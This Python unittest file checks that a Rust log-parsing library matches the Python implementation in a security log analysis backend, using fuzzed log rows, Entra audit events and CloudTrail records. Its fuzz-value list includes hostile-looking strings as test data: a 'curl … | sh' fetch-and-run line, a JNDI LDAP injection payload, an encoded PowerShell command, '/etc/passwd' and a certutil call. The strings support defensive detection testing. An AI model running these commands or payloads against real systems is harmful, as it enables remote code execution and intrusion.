"""The Rust library gives the columns, the fields and the facts of log rows as the Python code does.

FUSION_RS_TEXTS=<folder of log files> compares on real logs too. FUSION_RS_SUITES=1 runs the existing
suites with every call of these functions compared (about a minute)."""
import atexit
import glob
import json
import os
import random
import re
import subprocess
import sys
import time
import types
import unittest
from concurrent.futures import ThreadPoolExecutor

HERE = os.path.dirname(os.path.abspath(__file__))
sys.path.insert(0, HERE)
import _optional_deps  # noqa: E402,F401
sys.path.insert(0, os.path.join(HERE, "..", "modules", "backend"))
try:
    from services.fusion import fusion_rs as rs
except ImportError:
    rs = None
# The package itself needs the server's libraries; without this, sigma_event() quietly goes on without the module.
if "services.aws" not in sys.modules:
    sys.modules["services.aws"] = types.ModuleType("services.aws")
    sys.modules["services.aws"].__path__ = [os.path.join(HERE, "..", "modules", "backend", "services", "aws")]
from services.aws import cloudtrail_enrich as aws  # noqa: E402
from services.fusion import cloud_audit, external_logs as X  # noqa: E402

RND = random.Random(11)


def shown(v):
    """The value with its types and the order of its keys; half of a surrogate pair is U+FFFD in Rust."""
    return re.sub(r"(?<!\\)((?:\\\\)*)(?:(\\ud[89ab]..\\ud[c-f]..)|\\ud[89a-f]..)", lambda m: m[1] + (m[2] or "\\ufffd"), json.dumps(v, default=str))


def outcome(fn, *a):
    try:
        return shown(fn(*a))
    except Exception:                                      # noqa: BLE001 -- both must fail on the same input
        return "raised"


def paths():
    rs._rules_paths([X.RULES_PATH, *X.LOCAL_RULES])


def pairs(name):
    """(Rust, Python) as functions of the same plain arguments"""
    def scales(d):
        return {k: v if isinstance(v, str) else float(v) for k, v in d.items()}

    def normalize(rows, mapping, sc):
        stats, sc = {}, dict(sc or {})
        out = ORIGINAL["normalize"](rows, mapping, stats, sc)
        return out, stats.get("row_errors", 0), scales(sc)

    def judge(rows):
        rows = [{"n": dict(r["n"]), "raw": r["raw"]} for r in rows]
        kind, known = ORIGINAL["guess_type"](rows), ORIGINAL["recognized"](rows)
        ORIGINAL["_stopped_by_shutdown"](rows)
        return rows, kind, known

    def on_copy(fn):
        def call(n, *a):
            n = dict(n)
            got = fn(n, *a)
            return n if got is None else got
        return call
    return {
        "detect_columns": (rs._detect_columns, ORIGINAL["detect_columns"]),
        "_same_columns": (rs._same_columns, ORIGINAL["_same_columns"]),
        "normalize": (rs._normalize, normalize),
        "native_hits": (rs._native_hits, lambda raw: [(h[0]["id"], h[1], h[2]) for h in ORIGINAL["native_hits"](raw)]),
        "verdict": (rs._verdict, on_copy(lambda n, raw: ORIGINAL["_verdict"](n, ORIGINAL["native_hits"](raw)))),
        "sigma_event": (rs._sigma_event, ORIGINAL["sigma_event"]),
        "rule_fields": (rs._rule_fields, ORIGINAL["rule_fields"]),
        "facts": (rs._facts, FACTS),
        "enrich": (rs._enrich, on_copy(ENRICH)),
        "_aws_who": (rs._aws_who, ORIGINAL["_aws_who"]),
        "_event_who": (rs._event_who, on_copy(ORIGINAL["_event_who"])),
        "_cloud_who": (rs._cloud_who, on_copy(ORIGINAL["_cloud_who"])),
        "judge": (rs._judge, judge),
    }[name]


ORIGINAL = {k: getattr(X, k) for k in ("detect_columns", "_same_columns", "normalize", "native_hits", "_verdict", "sigma_event", "rule_fields", "guess_type",
                                       "recognized", "_stopped_by_shutdown", "_aws_who", "_event_who", "_cloud_who", "indicators")}
FACTS, ENRICH = cloud_audit.facts, aws.enrich
COUNT, BAD = {}, []


def compare(name, *a):
    COUNT[name] = COUNT.get(name, 0) + 1
    mine, theirs = pairs(name)
    try:
        got = shown(mine(*a))
    except TypeError:                                      # a value that no log row holds (bytes, a datetime)
        COUNT["not a log's value"] = COUNT.get("not a log's value", 0) + 1
        return
    except Exception:                                      # noqa: BLE001
        got = "raised"
    want = outcome(theirs, *a)
    if got != want and not (name == "facts" and want == "raised" and got == "{}"):
        at = next((i for i, (x, y) in enumerate(zip(got, want)) if x != y), 0)
        BAD.append(f"{name}: Rust ...{got[max(0, at - 60):at + 60]}... Python ...{want[max(0, at - 60):at + 60]}... of {str(a)[:150]}")


def watch():
    """Compare every call from here on: for the existing suites (`FUSION_RS_SUITES`)."""
    ts, inside = X._ts, []

    def around(name, fn, args):
        def call(*a, **k):
            # Not what a compared function calls itself, and not with a `_ts` that a test put in its place.
            if inside or X._ts is not ts:
                return fn(*a, **k)
            inside.append(1)
            try:
                paths()
                compare(name, *args(*a, **k))
                return fn(*a, **k)
            finally:
                inside.pop()
        return call
    for name in ("detect_columns", "sigma_event", "rule_fields", "_aws_who", "_event_who", "_cloud_who"):
        setattr(X, name, around(name, ORIGINAL[name], lambda *a, **k: a))
    X._same_columns = around("_same_columns", ORIGINAL["_same_columns"], lambda have, m, known: (set(have), m, known))
    X.native_hits = around("native_hits", ORIGINAL["native_hits"], lambda raw, _=None: (raw,))
    X.normalize = around("normalize", ORIGINAL["normalize"], lambda rows, m, stats=None, scales=None: (rows, m, scales))
    X._stopped_by_shutdown = around("judge", ORIGINAL["_stopped_by_shutdown"], lambda rows: (rows,))
    X.recognized = around("judge", ORIGINAL["recognized"], lambda rows: (rows,))
    cloud_audit.facts = around("facts", FACTS, lambda row: (row,))
    aws.enrich = around("enrich", ENRICH, lambda rec: (rec,))
    atexit.register(lambda: print("COMPARED", json.dumps([COUNT, BAD[:5], len(BAD)])))


ODD = ["", " ", "-", "N/A", "(null)", "none", "0", "4", "6", "15", "101", "-1", "3.5", "nan", "inf", "1e400", "٣", "²", "true", "yes", "High", "SEVERITY_LEVEL_HIGH", "a_critical", "medium_",
       "malicious", "Phishing", "10.0.0.5", "203.0.113.7:443", "1.2.3.4.5", "1.2.3", "300.1.2.3", "٣.1.1.1", "fe80::1", "2026-12-07T10:00:00.123Z", "2026-12-07 10:00:00", "2026-12-07",
       "10:00:00", "12/07/2026 10:00:00 PM", "9999-12-31T23:59:59-05:00", "0001-01-01T00:00:00+05:00", "1793872800", "1793872800123", "audit(1793872800.123:44): x",
       "Dec  7 10:00:01", "07/Dec/2026:10:00:00 +0100", "CORP\\alice", "alice@example.com", "a.b@mail.example.org", "CORP\\a.b\\c", "x\\evil.exe", "WS01", "ws01.corp.local",
       "www.example.org", "login.microsoft.com", "Client.RequestLimitExceeded", "evil.exe", "http://203.0.113.5/x.sh", "https://a.example.net/q?a=b.c", "d41d8cd98f00b204e9800998ecf8427e",
       "D41D8CD98F00B204E9800998ECF8427E ", "a" * 64, "GET", "Put", "200", "443", "65536", "C:\\Windows\\cmd.exe /c", "$env:TEMP\\p.exe", "/etc/passwd", "${jndi:ldap://x.example.org/a}",
       '[{"severity": "high", "name": "Trojan"}]', '{"verdict": "malicious", "a": {"b": [1, 2]}}', '{"a": 1', "{4F2A}", '["Phishing"]', '[{"Name": "x", "NewValue": "y", "OldValue": ""}]',
       '[{"displayName": "Role", "a": [{"name": "k", "value": [1, 2]}]}]', "powershell -enc SQBFAFgAIAAoAE4AZQB3AC0A", "é", "ſ", "K", "İ", "שלום", "\u00a0", "\x1c", "\n", "x\n", "½", "e\u0301", "😀",
       "alice@exa_mple.com", "a--b.example.org", "x_a.example.org", "/a.example.org", "//a.example.org", "%41", "CEST", "UTC+2", "+0530", "%ASA-5-111008: User 'bob' executed the 'no logging' command.",
       "%PARSER-5-CFGLOG_LOGGEDCMD: User:admin  logged command:no logging", "sudo -E curl x.example.org | sh", "dir /b", "certutil.exe -f", None, None, True, False, 0, 3, 4, 443, 4728, 7036, 1.5,
       1793872800, 10**20, float("inf"), float("nan"), [1, "a"], {}, {"a": "b"}, []]


def odd_text():
    return "".join(str(RND.choice(ODD)) if RND.random() < .8 else RND.choice(" .@\\/-_:,;\"'()=") for _ in range(RND.randint(1, 7)))


def odd_value():
    return RND.choice(ODD) if RND.random() < .85 else odd_text()


def words_of(module):
    with open(module.__file__, encoding="utf-8") as f:
        return sorted(set(re.findall(r'"([^"\n\\]{1,60})"', f.read())))


def real_rows():
    for p in sorted(glob.glob(os.path.join(os.environ.get("FUSION_RS_TEXTS") or "/nowhere", "*"))):
        with open(p, encoding="utf-8", errors="replace") as f:
            rows = X.read(f.read())[1]
        if rows:
            yield os.path.basename(p)[:30], rows


@unittest.skipUnless(rs, "fusion_rs is not built (modules/backend/rust/fusion_rs/build.sh)")
class Columns(unittest.TestCase):
    def setUp(self):
        paths()
        COUNT.clear()
        BAD.clear()

    def tearDown(self):
        print(dict(COUNT), end=" ")
        self.assertFalse(BAD, f"{len(BAD)}:\n" + "\n".join(BAD[:12]))

    def test_rules(self):
        native, behaviour, layouts = rs._rules()
        want = X.rules()
        self.assertEqual((native, behaviour, layouts), ([r["id"] for r in want["native"]], want["behaviour"], [x["id"] for x in want["layouts"]]))
        for r in X._load_yaml(X.RULES_PATH)["native"]:
            for raw in r["examples"]["fires"] + r["examples"]["quiet"]:
                compare("native_hits", raw)
                compare("verdict", {}, raw)
                compare("normalize", [raw], {}, None)

    def test_names_and_texts(self):
        names = [n for ns in X._NAMES.values() for n in ns.split()] + ["TimeGenerated [UTC]", "a.b.c", "container.host.name", "ruleInfo.name", "x (y) (z)", "", ".", "K.İ", "alertDetails.name"]
        names += [RND.choice(names) + RND.choice([".", "_", " ", "", "[UTC]", ".proxy.", "info."]) + RND.choice(names).upper() for _ in range(3000)]
        for n in names:
            self.assertEqual((rs._norm_name(n), sorted(rs._cands(n))), (X._norm_name(n), sorted(X._cands(n))), repr(n))
        texts = [str(v) for v in ODD] + [odd_text() for _ in range(6000)]
        texts += ["".join(RND.choice("ab1.-_@\\/ :F") for _ in range(RND.randint(3, 60))) for _ in range(6000)]
        texts += ["".join(RND.choice("aé٣.-_@\\/ 1") for _ in range(RND.randint(3, 60))) for _ in range(3000)]
        path = ["C:", "\\", "\\", " ", " ", "Windows Defender", "User Data", "CORP", "ann", ".txt", "Hklm", "HKEY_A", "u0026", "(x86)", "/", "--ca ", "/config=", "\"", "'", ":", "é", "a" * 41, "b.hiv", "$"]
        texts += ["".join(RND.choice(path) for _ in range(RND.randint(3, 12))) for _ in range(12000)]       # accounts beside paths
        for t, (shape, ind, ip, has) in zip(texts, rs._look(texts)):
            want = X._shape(t), list(X.indicators(t).values()), (X._IPV4.search(t) or [None])[0], bool(X._HASH.search(t))
            self.assertEqual((shape, ind, ip, has), want, repr(t))

    def test_severity(self):
        for col in ("severity", "priority", "alertSeverity", "rule.level", "level", "sev", "riskScore"):
            for _ in range(300):
                vals = [odd_value() for _ in range(RND.randint(0, 4))] + [RND.choice([1, 2, "3", 4.5, 9, 14, 60, "95", "low"]) for _ in range(RND.randint(1, 4))]
                scale = X._sev_scale(col, vals)

                def one(v):
                    try:
                        return X._severity(v, scale)
                    except (ValueError, OverflowError):
                        return "raised"
                got, sevs = rs._severities(col, vals)
                self.assertEqual((repr(got), sevs), (repr(scale if isinstance(scale, str) else float(scale)), [one(v) for v in vals]), (col, vals))

    def test_odd_rows(self):
        names = [RND.choice(ns.split()) for ns in X._NAMES.values() for _ in range(5)] + [
            "date", "time", "_line", "syslog_header", "timezone", "tz", "winlog.event_id", "EventID", "Channel", "http.host", "dns.query", "alerts.severity", "source.ip", "source.nat.ip",
            "event.severity", "uri", "method", "param1", "param2", "autostart", "riskEventTypes", "threatName", "c", "sn", "m", "c1", "c2", "text", "line", "Priority", "powershell_command",
            "shell_command", "intel.risk", "shoe", "IntegrityLevel", "msg", "K", "x"]
        for i in range(700):
            cols = RND.sample(names, RND.randint(1, 12))
            of = {c: [odd_value() for _ in range(RND.randint(1, 3))] for c in cols}
            rows = [{c: RND.choice(of[c]) if RND.random() < .8 else odd_value() for c in cols if RND.random() < .8} for _ in range(RND.choice((1, 3, 30, 400 if i < 20 else 9)))]
            compare("detect_columns", rows)
            m = outcome(X.detect_columns, rows)
            if m == "raised":
                continue
            m = json.loads(m)
            compare("normalize", rows, m, RND.choice([None, {}, {m.get("severity", "x"): RND.choice(["words", "inverted", 15, 10, 100])}]))
            have = set(RND.sample(cols, len(cols) // 2))
            other = {f: RND.choice(cols) for f in RND.sample(sorted(X._NAMES), 4)}
            compare("_same_columns", have, m, {**other, "_alt": {f: RND.sample(cols, min(2, len(cols))) for f in RND.sample(sorted(X._NAMES), 3)}})
            items = X.normalize(rows, m)
            for r in items:
                if RND.random() < .3:
                    r["n"].update(RND.choice([{"severity": "high"}, {"severity": "low", "rule": "x"}, {"detected_by": ["security-service-stopped"]}]))
                    r["raw"] = {**r["raw"], "EventID": RND.choice(["7036", 7036, 1074, "6006"])}
                    r["n"].setdefault("ts", RND.choice(["2026-12-07T10:00:00", "2026-12-07T10:00:59", "2026-12-07T10:01:30"]))
            compare("judge", items)
            for r in items[:12]:
                compare("verdict", r["n"], r["raw"])
                compare("sigma_event", r["raw"])

    def test_odd_cloud_rows(self):
        keys = [w for w in words_of(cloud_audit) if re.fullmatch(r"[A-Za-z0-9.]+", w)]
        ops = ["Add member to role", "Add eligible member to role.", "Add member to role completed (PIM activation)", "Add app role assignment to service principal", "Add service principal credentials",
               "Update application – Certificates and secrets management ", "Add owner to application.", "Create Temporary Access Pass", "Consent to application", "Add delegated permission grant.",
               "Update user", "Enable account", "Reset password (by admin)", "Update policy", "New-InboxRule", "Set-TransportRule", "UpdateInboxRules", "SecretGet", "VaultGet",
               "Microsoft.Authorization/roleAssignments/write", "MICROSOFT.COMPUTE/virtualMachines/delete", "Sign-in activity", "", "Add user"]
        props = ["Role.DisplayName", "Role.TemplateId", "AppRole.Value", "ConsentAction.Permissions", "ConsentContext.IsAdminConsent", "DelegatedPermissionGrant.Scope", "UserType",
                 "DelegatedPermissionGrant.ConsentType", "StrongAuthenticationPolicy", "FederatedIdentityCredentials", "Role.WellKnownObjectName"]
        vals = ["Global Administrator", "62e90394-69f5-4237-9190-012177145e10", '"Mail.Read Mail.ReadWrite.Shared x.Files.Read.All"', "True", "AllPrincipals", "Member", "Guest", '["10.0.0.0/8, 1.2.3.4"]',
                "", "Application.ReadWrite.All", "TenantAdmins", None, "User", "ServicePrincipal", "Service Principal", "Role", "alice@example.com", "MS-PIM", "AzureActiveDirectory", "Exchange",
                "Success", "Failure", "Started", "403", "Forbidden", "success", 0, 200, 7000215, "RoleManagement", "Mozilla/5.0", "https://graph.microsoft.com/v1.0/users/x", "AuditLogs",
                "https://kv.vault.azure.net/secrets/Name/12?api=1", "/subscriptions/a/providers/8e3af657-a8ff-443c-a75c-2fe8c4bcb635", "Azure AD PIM", "ManagedIdentitySignInLogs"]

        def prop():
            names = RND.choice([("displayName", "newValue", "oldValue"), ("Name", "NewValue", "OldValue"), ("Name", "Value", "x")])
            return dict(zip(names, (RND.choice(props + ["ForwardTo", "MoveToFolder", "MarkAsRead", "Name", "BlindCopyTo", "Actions"]), RND.choice([*vals, "RSS", "..", "ForwardToRecipientsAction"]), RND.choice(vals))))
        for _ in range(6000):
            row = {}
            for k in RND.sample(keys, RND.randint(1, 9)):
                k = RND.choice(["", "", "properties.", "azure.auditlogs.properties.", "o365.audit."]) + k
                row[k if RND.random() < .7 else k.title()] = RND.choice(vals) if RND.random() < .9 else odd_value()
            row[RND.choice(["OperationName", "operationName", "activityDisplayName", "Operation", "operationName.value", "event.action", "requestUri"])] = RND.choice(ops)
            target = [{RND.choice(["id", "ID"]): RND.choice(vals), "type": RND.choice(vals), "displayName": RND.choice(vals), "userPrincipalName": RND.choice(vals),
                       "modifiedProperties": [prop() for _ in range(RND.randint(0, 3))]} for _ in range(RND.randint(0, 2))]
            n = RND.randint(0, 5)
            if n < 2:
                row["TargetResources"] = json.dumps(target) if n else target
            elif n == 2:
                for i in range(12):
                    for k, v in prop().items():
                        row[f"azure.auditlogs.properties.target_resources.{i % 3}.modified_properties.{i}.{k}"] = v
                    row[f"azure.auditlogs.properties.target_resources.{i}.{RND.choice(['type', 'display_name', 'user_principal_name'])}"] = RND.choice(vals)
            elif n == 3:
                row.update({f"ModifiedProperties.{RND.choice(props)}.{RND.choice(['NewValue', 'OldValue'])}": RND.choice(vals) for _ in range(4)})
            elif n == 4:
                row["Workload"], row["Parameters" if RND.random() < .7 else "OperationProperties"] = RND.choice(vals), json.dumps([prop() for _ in range(5)])
            compare("facts", row)
            flat = X._flat(row)
            compare("sigma_event", flat)
            compare("_cloud_who", RND.choice([{}, {"user": "alice@example.com"}, {"users": ["b", "a"]}]), {"intact.cloud": "entra", **FACTS(flat)})

    def test_odd_requests(self):
        keys = [w for w in words_of(aws) if re.fullmatch(r"[A-Za-z0-9-]+", w)]
        names = sorted(k for k in keys if re.match(r"(Put|Create|Update|Set|Add|Copy|Modify|Delete|Register|Get)[A-Z]", k))
        policy = {"Statement": [{"Effect": "Allow", "Action": ["*"], "Principal": "*"}]}
        parts = [policy, json.dumps(policy), "%7B%22Statement%22%3A%7B%22Effect%22%3A%22Allow%22%2C%22Action%22%3A%22s3%3APutObject%22%2C%22Principal%22%3A%22%2A%22%7D%7D",
                 {"Statement": {"Effect": "Allow", "Action": ["iam:PassRole", "lambda:CreateFunction", "ec2:*"], "Principal": {"AWS": ["arn:aws:iam::210987654321:root", "*"]}}},
                 {"Statement": [{"Effect": "Allow", "Action": "iam:CreateAccessKey", "Principal": {"AWS": "123456789012"}, "Condition": {"a": 1}}, 3]},
                 {"items": [{"ipProtocol": "tcp", "fromPort": 22, "toPort": "22", "ipRanges": {"items": [{"cidrIp": "0.0.0.0/0"}]}, "ipv6Ranges": [{"cidrIpv6": "::/0"}]}, {"ipProtocol": -1}]},
                 [{"fromPort": 80, "toPort": 8080, "cidrs": ["0.0.0.0/0"], "ipv6Cidrs": "::/0"}], {"from": 3000, "to": float("inf")}, "10.0.0.0/8", "0.0.0.0/0", "allow", "deny", True, False, "true",
                 "false", "all", ["all", "210987654321"], "123456789012", "210987654321", {"add": {"items": [{"group": "all"}, {"userId": "210987654321"}]}}, {"add": [{"userId": 5}]}, "restore", "policy",
                 "share", "arn:aws:iam::aws:policy/AdministratorAccess", "arn:aws:iam::aws:policy/AmazonS3FullAccess", [{"arn": "arn:aws:iam::aws:policy/PowerUserAccess"}, "x"],
                 {"Policy": json.dumps(policy)}, {"policy": policy}, {"endpointPublicAccess": True, "publicAccessCidrs": []}, {"clusterLogging": [{"enabled": False}]},
                 [{"includeManagementEvents": False, "readWriteType": "All"}], [{"fieldSelectors": [{"field": "eventCategory", "equals": ["Management"]}]}], [{"privileged": True}],
                 {"Rule": {"ApplyServerSideEncryptionByDefault": {"KMSMasterKeyID": "arn:aws:kms:us-east-1:210987654321:key/a"}}}, "arn:aws:kms:us-east-1:210987654321:key/a", "eu-west-1", "p4d.24xlarge",
                 {"value": "t3.micro"}, {"Rule": [{"Status": "Enabled", "Expiration": {"Days": "1"}}, {"Expiration": {"Days": 30.5}}]}, "aws:kms", "/b/key", "b", "bob", {"RestrictPublicBuckets": False},
                 "AllUsers", None, "", 0, float("nan"), {"AWS": "*"}, "*"]
        for i in range(12000):
            rp = {k: RND.choice(parts) for k in RND.sample(keys, 12)}
            if RND.random() < .8:                          # what the event's own request has, more often than chance
                for k in ("policyDocument", "ipPermissions", "portInfos", "cidrBlock", "policy", "bucketPolicy", "policyArn", "userName", "attributes", "launchPermission", "LifecycleConfiguration",
                          "instanceType", "logging", "kmsKeyId", "eventSelectors", "advancedEventSelectors", "principals", "valuesToAdd", "attributeName", "ServerSideEncryptionConfiguration",
                          "assumeRolePolicyDocument", "resourcesVpcConfig", "sourceRegion", "PublicAccessBlockConfiguration", "accountIdsToAdd", "permissionType", "principal", "containerDefinitions",
                          "policyArns", "x-amz-server-side-encryption", "x-amz-copy-source", "bucketName", "portRange", "ruleAction", "accessPolicies"):
                    if RND.random() < .35:
                        rp[k] = RND.choice(parts)
            rec = {"eventName": RND.choice(names), "eventSource": RND.choice(["ram.amazonaws.com", "s3.amazonaws.com"]), "requestParameters": rp, "awsRegion": "us-east-1",
                   "recipientAccountId": RND.choice(["123456789012", None]), "errorCode": RND.choice(["AccessDenied", "", None, "x"]), "errorMessage": RND.choice([None, "User is not authorized to"]),
                   "userAgent": RND.choice(["aws-cli/2 md/kali", "Mozilla/5.0", "console.amazonaws.com", "exec-env/AWS_Lambda_python", "CloudShell", None, "Pacu"]),
                   "userIdentity": {"type": RND.choice(["IAMUser", "AssumedRole", "Root", None, "AWSService"]), "accountId": "123456789012", "userName": RND.choice(["bob", "eve", None]),
                                    "arn": RND.choice(["arn:aws:sts::1:assumed-role/x/i-0123456789abcdef0", "arn:aws:sts::1:assumed-role/AWSReservedSSO_Admin_1/eve", "arn:aws:iam::1:root", None]),
                                    "sessionContext": RND.choice([None, {"sessionIssuer": {"userName": "AWSReservedSSO_x"}}, {"sessionIssuer": "x"}, "x"])},
                   "responseElements": {"resourceShareAssociations": [{"external": RND.choice([True, False])}]}}
            compare("enrich", rec)
            if i < 500:
                flat = X._flat(rec)
                compare("sigma_event", flat)
                compare("_aws_who", flat)

    def test_who_of_windows_events(self):
        for _ in range(3000):
            raw = {"EventID": RND.choice([4624, 4728, 4728.0, "4728", 4799, None, True]), "Computer": RND.choice(["WS01.corp.example", "", None, "corp"])}
            for k in ("TargetUserName", "TargetDomainName", "SubjectUserName", "SubjectDomainName"):
                if RND.random() < .8:
                    raw[k] = RND.choice(["alice", "WS01$", "-", "", None, "CORP", "ws01", "NT AUTHORITY", "SYSTEM", "a@example.com", "WORKGROUP", " bob ", "corp.example", "Window Manager"])
            compare("_event_who", RND.choice([{}, {"user": "alice", "host": "x"}, {"user": "NT AUTHORITY\\SYSTEM"}, {"user": "WS01$"}, {"user": "\\x"}]), raw)

    @unittest.skipUnless(os.environ.get("FUSION_RS_TEXTS"), "no folder of logs named")
    def test_real_logs(self):
        speed = []
        for name, rows in real_rows():
            t0 = time.time()
            m = X.detect_columns(rows)
            t1 = time.time()
            out = X.normalize(rows, m)
            t2 = time.time()
            events = [X.sigma_event(r) for r in rows]
            t3 = time.time()
            speed.append([name, len(rows), t1 - t0, t2 - t1, t3 - t2, *min(rs._columns_speed(rows) for _ in range(3))])
            self.assertEqual(shown(rs._detect_columns(rows)), shown(m), name)
            got, errors, _ = rs._normalize(rows, m)
            for a, b, r in zip(got, out, rows):
                COUNT["rows"] = COUNT.get("rows", 0) + 1
                if shown(a["n"]) != shown(b["n"]) or a["raw"] != r:
                    BAD.append(f"{name}: {shown(a['n'])[:200]} {shown(b['n'])[:200]}")
            for e, r in zip(events, rows):
                if shown(rs._event_of(r)) != shown(e):
                    BAD.append(f"{name}: the event of a row differs: {[k for k in e if e[k] != rs._event_of(r).get(k)][:9]}")
            compare("judge", out[:3000])
            for piece in (rows[:3], rows[5:55]):
                compare("detect_columns", piece)
        print("\nseconds: columns, fields, event: Python | Rust")
        for name, n, *t in speed:
            print(f"{name:32}{n:7}" + "".join(f"{x:8.2f}" for x in t[:3]) + " |" + "".join(f"{x:9.4f}" for x in t[3:]))

    @unittest.skipUnless(os.environ.get("FUSION_RS_SUITES"), "FUSION_RS_SUITES is not set")
    def test_existing_suites(self):
        """Each suite that uses these functions, in a process of its own with every call compared."""
        use = re.compile(r"external_logs|cloud_audit|cloudtrail_enrich")
        suites = [p for p in sorted(glob.glob(os.path.join(HERE, "test_*.py"))) if "fusion_rs" not in p and use.search(open(p, encoding="utf-8").read())]
        code = "import runpy, sys; sys.path.insert(0, sys.argv[1]); import test_fusion_rs_columns as T; T.watch(); p = sys.argv[2]; sys.argv = [p]; runpy.run_path(p, run_name='__main__')"

        def run(p):
            t = time.time()
            r = subprocess.run([sys.executable, "-W", "ignore", "-c", code, HERE, p], capture_output=True, text=True, timeout=600)
            line = [ln for ln in r.stdout.splitlines() if ln.startswith("COMPARED ")]
            return os.path.basename(p), json.loads(line[-1][9:]) if line else None, time.time() - t
        with ThreadPoolExecutor(3) as pool:
            for name, got, secs in pool.map(run, suites):
                print(f"\n{name} {secs:.0f}s {got and got[0]}", end="")
                self.assertIsNotNone(got, name)
                for k, v in got[0].items():
                    COUNT[k] = COUNT.get(k, 0) + v
                BAD.extend(f"{name}: {b}" for b in got[1])


if __name__ == "__main__":
    unittest.main()
